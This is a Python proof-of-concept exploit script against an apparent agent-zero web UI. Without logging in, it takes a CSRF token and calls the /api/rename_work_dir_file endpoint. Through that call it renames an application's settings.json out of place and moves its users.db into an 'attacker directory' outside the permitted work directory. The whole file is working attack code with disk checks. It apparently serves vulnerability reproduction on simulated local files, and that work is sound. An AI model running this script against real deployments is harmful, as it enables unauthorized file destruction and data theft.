# -*- coding: utf-8 -*-
"""
exp_v5_rename.py -- V5 FileBrowser API unauthorized arbitrary file rename reproduction exp [real payload version]
================================================================
sink: helpers/file_browser.py:210 (os.rename, rename_item)
      helpers/file_browser.py:260 (os.rename, move_items cross-directory move)
API:  POST /api/rename_work_dir_file (action=rename / move)
chain:   RenameWorkDirFile.process -> FileBrowser.rename_item / move_items
         -> _entry_path (same as V4, check is nominal) -> os.rename

Real payload (destructive rename + cross-directory move, simulating real attack behavior):
  Construct MTF5_App/ (config/settings.json + data/users.db real-content files):
  1) action=rename:  settings.json -> settings.json.bak   (destroy application config)
  2) action=move:    data/users.db -> <attacker directory>/  (sensitive data exfiltration)
  Verify disk state -- payload effect is the vulnerability effect: arbitrary file rename/move.

Usage:
    python exp_v5_rename.py
Environment variables:
    TARGET=http://127.0.0.1:5000
    A0_HOME=<agent-zero-main source root>
"""
import os
import shutil
import sys

import requests

TARGET = os.environ.get("TARGET", "http://127.0.0.1:5000")
A0_HOME = os.environ.get("A0_HOME", r"C:\agent-zero\agent-zero-main")
# simulated application directory outside workdir
APP_ROOT = os.path.join(os.path.dirname(A0_HOME), "MTF5_App")
EXFIL_DIR = os.path.join(os.path.dirname(A0_HOME), "MTF5_exfil")
BROWSER_BR = "/" + os.path.abspath(APP_ROOT).replace("\\", "/").split(":", 1)[1].lstrip("/")
EXFIL_BR = "/" + os.path.abspath(EXFIL_DIR).replace("\\", "/").split(":", 1)[1].lstrip("/")
HTTP_TIMEOUT = int(os.environ.get("EXP_HTTP_TIMEOUT", "20"))

SETTINGS = os.path.join(APP_ROOT, "config", "settings.json")
USERS_DB = os.path.join(APP_ROOT, "data", "users.db")


def build_app():
    os.makedirs(os.path.dirname(SETTINGS), exist_ok=True)
    with open(SETTINGS, "w", encoding="utf-8") as f:
        f.write('{\n  "app": "MTF5",\n  "mode": "production",\n'
                '  "db_path": "data/users.db"\n}\n')
    os.makedirs(os.path.dirname(USERS_DB), exist_ok=True)
    with open(USERS_DB, "w", encoding="utf-8") as f:
        f.write("SIMULATED USER DB: 128 users / 3421 sessions\n")


def reset():
    shutil.rmtree(APP_ROOT, ignore_errors=True)
    shutil.rmtree(EXFIL_DIR, ignore_errors=True)
    build_app()


def main():
    # 1) Fresh session: no login, no credentials
    s = requests.Session()
    s.trust_env = False

    try:
        r = s.get(TARGET + "/api/csrf_token",
                  headers={"Origin": TARGET}, timeout=HTTP_TIMEOUT)
        r.raise_for_status()
        token = r.json()["token"]
    except Exception as exc:
        sys.exit("[!] Unable to get CSRF token: %s (start run_ui.py first)" % exc)

    reset()
    print("=" * 72)
    print("[V5] FileBrowser API unauthorized arbitrary file rename [real payload: rename + move]")
    print("=" * 72)
    print("sink: helpers/file_browser.py:210 os.rename (rename_item)")
    print("                     file_browser.py:260 os.rename (move_items)")
    print("API:  POST /api/rename_work_dir_file (action=rename / move)")
    print("Construct application directory (outside workdir): %s" % BROWSER_BR)
    print("  Before rename: settings.json exists =", os.path.exists(SETTINGS),
          " users.db exists =", os.path.exists(USERS_DB))
    print()

    # 2) Unauthorized destructive rename: settings.json -> settings.json.bak
    try:
        r = s.post(TARGET + "/api/rename_work_dir_file",
                   json={"action": "rename",
                         "path": BROWSER_BR + "/config/settings.json",
                         "newName": "settings.json.bak", "currentPath": "/"},
                   headers={"Origin": TARGET, "X-CSRF-Token": token,
                            "Content-Type": "application/json"},
                   timeout=HTTP_TIMEOUT)
    except Exception as exc:
        sys.exit("[!] rename request failed: %s" % exc)
    print(">>> [rename] settings.json -> settings.json.bak")
    print("<<< HTTP %s | %s" % (r.status_code, r.text[:120]))
    rename_ok = (not os.path.exists(SETTINGS)) and \
        os.path.exists(os.path.join(APP_ROOT, "config", "settings.json.bak"))
    print("   Disk verification: old name gone=%s new name appears=%s"
          % (not os.path.exists(SETTINGS),
             os.path.exists(os.path.join(APP_ROOT, "config", "settings.json.bak"))))

    # 3) Unauthorized cross-directory move: users.db -> attacker directory
    os.makedirs(EXFIL_DIR, exist_ok=True)
    try:
        r = s.post(TARGET + "/api/rename_work_dir_file",
                   json={"action": "move", "paths": [BROWSER_BR + "/data/users.db"],
                         "destinationPath": EXFIL_BR, "currentPath": "/"},
                   headers={"Origin": TARGET, "X-CSRF-Token": token,
                            "Content-Type": "application/json"},
                   timeout=HTTP_TIMEOUT)
    except Exception as exc:
        sys.exit("[!] move request failed: %s" % exc)
    print()
    print(">>> [move] data/users.db -> %s (attacker directory)" % EXFIL_BR)
    print("<<< HTTP %s | %s" % (r.status_code, r.text[:120]))
    exfil_ok = (not os.path.exists(USERS_DB)) and \
        os.path.exists(os.path.join(EXFIL_DIR, "users.db"))
    print("   Disk verification: source gone=%s attacker directory has users.db=%s"
          % (not os.path.exists(USERS_DB),
             os.path.exists(os.path.join(EXFIL_DIR, "users.db"))))

    ok = rename_ok and exfil_ok
    print()
    print("[V5] Result:", "VULNERABLE -- unauthorized destructive rename + sensitive data exfiltrated to attacker directory"
          if ok else "chain not closed (see output above)")
    # Defensive cleanup
    shutil.rmtree(APP_ROOT, ignore_errors=True)
    shutil.rmtree(EXFIL_DIR, ignore_errors=True)
    sys.exit(0 if ok else 3)


if __name__ == "__main__":
    main()
